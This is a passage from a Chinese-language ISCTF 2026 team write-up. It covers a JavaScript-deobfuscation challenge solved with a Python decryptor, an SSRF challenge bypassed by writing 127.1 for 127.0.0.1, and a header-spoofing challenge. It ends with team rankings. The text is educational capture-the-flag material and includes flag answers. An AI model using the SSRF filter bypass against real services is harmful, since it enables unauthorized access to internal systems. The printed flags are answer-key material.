            }
            for (let _0x20d528 = -0x569 + -0x1478 + 0x5 * 0x52d, _0x2f8cdb = _0x3c5842['length']; _0x20d528 < _0x2f8cdb; _0x20d528++) {
                _0x37bb6d += '%' + ('00' + _0x3c5842['charCodeAt'](_0x20d528)['toString'](-0x1501 * 0x1 + 0x18ca + -0x3b9 * 0x1))['slice'](-(0x10b7 + 0xfe * 0x23 + -0x336f));
            }
            return decodeURIComponent(_0x37bb6d);
        };
        a0_0x4d91['QpGbJU'] = _0x2aafde, a0_0x4d91['TiegLO'] = {}, a0_0x4d91['MCmMKa'] = !![];
    }
    const _0x3360d7 = _0x2dbf55[0x52 + -0x1de0 * 0x1 + 0x246 * 0xd];
    a0_0x4d91['ENsrXs'] !== _0x3360d7 && (a0_0x4d91['TiegLO'] = {}, a0_0x4d91['ENsrXs'] = _0x3360d7);
    const _0x180844 = a0_0x4d91['TiegLO'][_0x2f5750];
    return _0x180844 === undefined ? (_0x24c3cf = a0_0x4d91['QpGbJU'](_0x24c3cf), a0_0x4d91['TiegLO'][_0x2f5750] = _0x24c3cf) : _0x24c3cf = _0x180844, _0x24c3cf;
}
function a0_0x5167() {
    const _0x43444c = [
        'B250zw4',
        'ywrKrxy',
        'C3rLBMu',
        'ANnVBG',
        'nJGXmtyWr2rjCLvj',
        'oMLZy3q',
        'zw50tgK',
        'CNvUDgK',
        'BM8TC3q',
        '5QcH6AQm5A6m5OIq',
        'DxrMltG',
        'BgvUz3q',
        'mJm0mJbUwK9yvgu',
        '5QcH6AQm5lIT4OcM',
        'z2v0rwW',
        'BgvK',
        'B2rLqxq',
        'zgvJB2q',
        'zgLZywi',
        'y2HHCKm',
        'C2LK',
        'DhH0',
        'l2fWAs8',
        'ntG4mtzuEhntwfe',
        'odG2nty3AKD5seru',
        'C3rHDhu',
        'zw1LBNq',
        'nJq4mtm3mgHXrefbta',
        'y2XPy2S',
        'mtbouLrjwhK',
        'mtGXohfPwgDyyG',
        'qNLjza',
        'mta0mde1nZHSB1zQwK0',
        'zw5J',
        'x192',
        'Dgv4Dem',
        'nJK1DMDttMn4',
        'mtm5mdK0ngrtDKX1qG',
        'mtjkvhnyCxy',
        'ywDHAw4',
        'Aw11Ba',
        'B3jL'
    ];
    a0_0x5167 = function () {
        return _0x43444c;
    };
    return a0_0x5167();
}
;(function () {
    var _0x5c2e = { '\x74': '', '\x73': 0 };
    function _0x1f7a(_0x3a9d) {
        _0x5c2e['\x73'] = _0x3a9d;
        _0x5c2e._bp7f3a9 = _0x3a9d;
        return _0x5c2e['\x73'];
    }
    window['\x5f\x5f\x76'] = _0x1f7a;
    window['\x68\x69\x6e\x74'] = function () {
        return 175;
    };
})();
```

**分析**

- js逆向

##### 2. 抓包

```shell
Request URL
http://110.42.47.164:32079/api/runtime
Request method
GET
Status code
200 OK
```

```json
{
    "s": "9817c7b2359aef17",
    "t": "GzeUtW1qgz8UMQY6ioS9z3YQk+XsGaFdtAB1DCjuzPiAcoWl8wau"
}
```

**分析**

- 得到两个密钥

##### 3. 编写脚本

```python
import base64
import json
import sys
import urllib.request

s = "9817c7b2359aef17"
t = "GzeUtW1qgz8UMQY6ioS9z3YQk+XsGaFdtAB1DCjuzPiAcoWl8wau"

def decrypt(s: str, t: str) -> str:
    # FNV-1a 计算种子：key = s + ':isctf'
    x = (0x9B8D723D + 0xA53C27AB - 0x77F91B * 0x199) & 0xFFFFFFFF
    for ch in s + ":isctf":
        x = ((x ^ ord(ch)) * 16777619) & 0xFFFFFFFF
    # xorshift32 生成 16 字节密钥流
    ks = []
    for _ in range(16):
        x ^= (x << 13) & 0xFFFFFFFF
        x ^= x >> 17
        x ^= (x << 5) & 0xFFFFFFFF
        ks.append(x & 0xFF)
    # 逐字节异或解密
    data = base64.b64decode(t)
    return bytes(b ^ ks[i % 16] ^ ((i * 31 + 17) & 0xFF) for i, b in enumerate(data)).decode()

print(decrypt(s, t))
```

---

#### 题目答案

##### 脚本

```python
脚本如上
```

##### Flag

```flag
ISCTF{046d41eb934d4478bffe777884262d87}
```



### 账单导出哈

#### 题目介绍

> 欢迎来到 yunhub哈 —— 一个极简的云端账单管理平台。
>
> 你可以注册/登录、查看自己的订单、导出账单，还能把账单同步到“云端地址”。
> 平台贴心地准备了一个安全检查接口。
> 但安全这回事，往往没那么简单。
> 已知系统内存在三个历史账号：yunbai、butty、alalei。

---

#### 解题过程

##### 1. 查看题目

订单管理系统

登录无SSTI，无SQLit，命令注入SRC等

注册账号进入管理界面

##### 2. 爆破接口

得到/api/oder/<uid>可查看订单

##### 3. 拿UID

/api/export可导出订单，抓包拿到我的UID

```shell
b3JkZXI6MzE1ZGRkMDUtNThjMi00M2FlLThkYWEtODNlY2U5ZTIxMjNh
```

```shell
order:315ddd05-58c2-43ae-8daa-83ece9e2123a
```

##### 4. 查看我的订单

```shell
/api/order/315ddd05-58c2-43ae-8daa-83ece9e2123a
```

```shell
{"amount":999.99,"created_at":"2026-01-10 10:35:00","order_id":"315ddd05-58c2-43ae-8daa-83ece9e2123a","receipt_ref":"http://127.0.0.1:8081/receipt/846cc667-6f21-41f4-880b-94fd07ecee23","remark":"*** 该内容需在渲染服务中查看 ***","status":"archived","title":"企业专属账单归档"}
```

**分析**

- 题目提示我们SSRF这个本地网址http://127.0.0.1:8081/receipt/846cc667-6f21-41f4-880b-94fd07ecee23

##### 5. 镜像网址

```shell
http://110.42.47.164:32014/api/export
POST {"mirror":"http://127.0.0.1:8081/receipt/846cc667-6f21-41f4-880b-94fd07ecee23"}
```

```json
{
  "context": "b3JkZXI6MzE1ZGRkMDUtNThjMi00M2FlLThkYWEtODNlY2U5ZTIxMjNh",
  "generated_at": "2026-11-17 11:58:47",
  "mirror_result": {
    "error": "target address is not allowed"
  },
  "order_count": 0,
  "range": {},
  "total_amount": 0,
  "user": "probie"
}
```

**分析**

- 被Waf了，我们可用`127.1`替代`127.0.0.1`这个点分十进制写法绕过

```shell
蓝鲨 × ISCTF
yunhub · 订单中心
我的订单
退出
蓝鲨小鲨鱼我的订单
http://127.1:8081/receipt/846cc667-6f21-41f4-880b-94fd07ecee23
导出账单
当前登录：probie

订单号	项目	金额	状态	时间	
暂无订单
蓝鲨小鲨鱼智能账单推荐
根据全站活跃度推荐

企业专属账单归档
￥999.99 · archived
账单导出结果
{
  "context": "b3JkZXI6MzE1ZGRkMDUtNThjMi00M2FlLThkYWEtODNlY2U5ZTIxMjNh",
  "generated_at": "2026-11-17 11:59:55",
  "mirror_result": {
    "body": "{\"amount\":999.99,\"created_at\":\"2026-01-10 10:35:00\",\"order_id\":\"315ddd05-58c2-43ae-8daa-83ece9e2123a\",\"remark\":\"ISCTF{62bdfa1f802da0bc217e49f46757ba68}\",\"status\":\"archived\",\"title\":\"企业专属账单归档\"}\n",
    "status": 200
  },
  "order_count": 0,
  "range": {},
  "total_amount": 0,
  "user": "probie"
}
蓝鲨 × ISCTF
蓝鲨信息 Blue Shark Info
yunhub 订单中心 · ISCTF 2026 高校联合安全技能挑战赛
```

---

#### 题目答案

##### Flag

```flag
ISCTF{62bdfa1f802da0bc217e49f46757ba68}
```



### 王的体检报告

#### 题目介绍

> 「校园网络安全技能挑战赛」官网由外包连夜赶工上线。作为赛前安全体检员，你受会务组委托对官网做一次全站体检——四层部署失误，一层都不能漏。谁先做完全站体检，赛会的 master flag 就归谁。
>
> 官网首页会给出剧情引导：体检员的第一步是摸清网站的"规矩"——robots.txt

---

#### 解题过程

##### 1. 查看robots.txt

```html
/robots.txt
```

```shell
User-agent: *
Disallow: /api/healthcheck
Disallow: /vip-daycare

# 乌托邦·王：外包说 robots.txt 是给搜索引擎看的，没人会来这里翻。
# --- 赛事筹备组备注（2026-11-02）---
# 体检接口只给内部扫描器用，千万别用浏览器直接访问（会 405）。
# 内网入口页同理，别让选手乱点。
```

##### 2. 查看api

```html
/vip-daycare
```

**分析**

- 得到工具：UtopiaHealthScanner
- 得到网址：http://110.42.47.164:32042/vip-daycare

```shell
api.utopia-lab.internal — response
$ curl http://<实例地址>/api/healthcheck
HTTP/1.1 405 Method Not Allowed
Allow: POST
# 该接口只接受 POST 请求。浏览器地址栏只会发 GET——
# 试试 curl -X POST，或者开发者工具里改一下？
一句话：HTTP 不只有 GET。每个接口都有『允许的方法』——用错了方法，服务器会明确告诉你 405，而允许的方法就写在 Allow 响应头里。
```

**分析**

- 基础的HTML请求

##### 3. 完成任务

```html
http://110.42.47.164:32042/api/healthcheck
POST
User-Agent UtopiaHealthScanner
Referer http://110.42.47.164:32042/vip-daycare
```

```json
{"msg":"\u4f53\u68c0\u901a\u8fc7\u3002\u4ee5\u4e0b\u662f\u4e00\u6b21\u6027\u53d6\u4ef6\u51ed\u8bc1\u4e0e\u53d6\u4ef6\u5730\u5740\uff08\u7528\u540e\u5373\u711a\uff0c\u8bf7\u7acb\u5373\u4f7f\u7528\uff09\uff1a","next_target_path":"vip-daycare-preview-8b41e6","next_target_token":"48wQbBH3rpLSKclrRHPQLAfj5Zhai8KPhE3xH41mXlI","ok":true,"set_cookie_hint":"Cookie: next-target=<\u53d6\u4ef6\u51ed\u8bc1>"}
```

**分析**

- next_target_path：vip-daycare-preview-8b41e6
- next_target_token：48wQbBH3rpLSKclrRHPQLAfj5Zhai8KPhE3xH41mXlI

##### 4. 访问答案

```html
http://110.42.47.164:32042/vip-daycare/preview/vip-daycare-preview-8b41e6
Cookie 48wQbBH3rpLSKclrRHPQLAfj5Zhai8KPhE3xH41mXlI
```

```json
{"flag":"ISCTF{52ca94d39cbaaeae4ea000bee55100ca}","msg":"\u4f53\u68c0\u5b8c\u6210\u2014\u2014master flag \u5df2\u4ea4\u4ed8\u3002\u8d5b\u4e8b\u56e0\u4f60\u800c\u66f4\u5b89\u5168\u3002","ok":true}
```

**分析**

- 主要还是这个路由接口很难想到，扫描也扫描不出来

---

#### 题目答案

##### Flag

```flag
ISCTF{52ca94d39cbaaeae4ea000bee55100ca}
```



# 团队介绍

## 名称

**菜鸟与鸟的宝宝们**



## 口号

**嗷呜~**



## 成员

### 队长

- **probie**

### 队员

- **Rekjo**
- **chen**



## 留言

### probie

- **嗷呜~**

### Rekjo

- **嗷呜~**

### chen

- **嗷呜~**



# 团队成果

截至`2026.11.20-13.15`

## 排名

- **社会赛道：6 / 1000+**
- **全部赛道：24 / 2000+**

## 解题

- **66 / 75**

## 分数

- **41024 / 50000+**